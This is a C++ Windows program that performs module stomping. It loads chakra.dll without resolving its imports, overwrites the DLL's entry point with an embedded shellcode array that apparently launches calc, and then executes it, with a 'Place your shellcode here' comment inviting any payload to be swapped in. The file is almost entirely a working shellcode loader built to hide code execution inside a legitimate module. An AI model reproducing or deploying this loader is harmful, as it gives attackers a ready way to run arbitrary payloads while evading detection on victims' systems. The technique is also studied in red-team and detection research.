#include <windows.h>
#include <stdio.h>
#include <stdint.h>

// https://github.com/Cracked5pider/Stardust/blob/main/test/stomper.cc

typedef VOID(*ScEntry)(_In_ void*);

// Place your shellcode here
unsigned char shellcode[] = "\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
"\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
"\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
"\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
"\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
"\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
"\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
"\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
"\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
"\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
"\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
"\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
"\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
"\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
"\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
"\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b"
"\x6f\x87\xff\xd5\xbb\xf0\xb5\xa2\x56\x41\xba\xa6\x95\xbd"
"\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
"\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
"\xd5\x63\x61\x6c\x63\x00";

int main(void) {
    ScEntry               entry = { nullptr };
    uint32_t              file_length = sizeof(shellcode);
    uintptr_t             image_base = { 0 };
    PIMAGE_NT_HEADERS     nt_header = { nullptr };
    PIMAGE_SECTION_HEADER sec_header = { nullptr };
    DWORD                 protection = { 0 };

    printf("[*] shellcode buffer @ %p [%u bytes]\n", shellcode, file_length);

    // Load chakra.dll without resolving imports (to patch its .text section)
    if (!(image_base = reinterpret_cast<uintptr_t>(
        LoadLibraryExA("chakra.dll", nullptr, DONT_RESOLVE_DLL_REFERENCES)))) {
        printf("[-] LoadLibraryExA Failed: %lu\n", GetLastError());
        return 1;
    }

    printf("[*] loaded \"chakra.dll\" @ 0x%llx\n", image_base);

    nt_header = reinterpret_cast<PIMAGE_NT_HEADERS>(image_base + reinterpret_cast<PIMAGE_DOS_HEADER>(image_base)->e_lfanew);
    sec_header = IMAGE_FIRST_SECTION(nt_header);

    // Find the .text section
    for (int i = 0; i < nt_header->FileHeader.NumberOfSections; i++) {
        if (strcmp(reinterpret_cast<char*>(sec_header[i].Name), ".text") == 0) {
            sec_header = &sec_header[i];  // point to the .text section header
            break;
        }
    }

    entry = reinterpret_cast<ScEntry>(
        image_base + nt_header->OptionalHeader.AddressOfEntryPoint);
    image_base = image_base + sec_header->VirtualAddress;

    printf("[*] target code section @ 0x%llx [%lu bytes]\n",
        image_base, sec_header->SizeOfRawData);
    printf("[*] entry point @ %p\n", entry);

    // Make .text writable
    if (!VirtualProtect(
        reinterpret_cast<LPVOID>(image_base),
        sec_header->SizeOfRawData,
        PAGE_READWRITE,
        &protection)) {
        printf("[-] VirtualProtect (RW) Failed: %lu\n", GetLastError());
        return 1;
    }

    // Copy shellcode to the entry point (overwriting original code)
    memcpy(reinterpret_cast<void*>(entry), shellcode, file_length);

    // Restore original memory protection
    if (!VirtualProtect(
        reinterpret_cast<LPVOID>(image_base),
        sec_header->SizeOfRawData,
        protection,
        &protection)) {
        printf("[-] VirtualProtect (restore) Failed: %lu\n", GetLastError());
        return 1;
    }

    puts("[*] wrote shellcode into target module");
    puts("[*] press enter to execute...");
    getchar();

    entry(nullptr);   // execute the shellcode
    getchar();

    return 0;
}
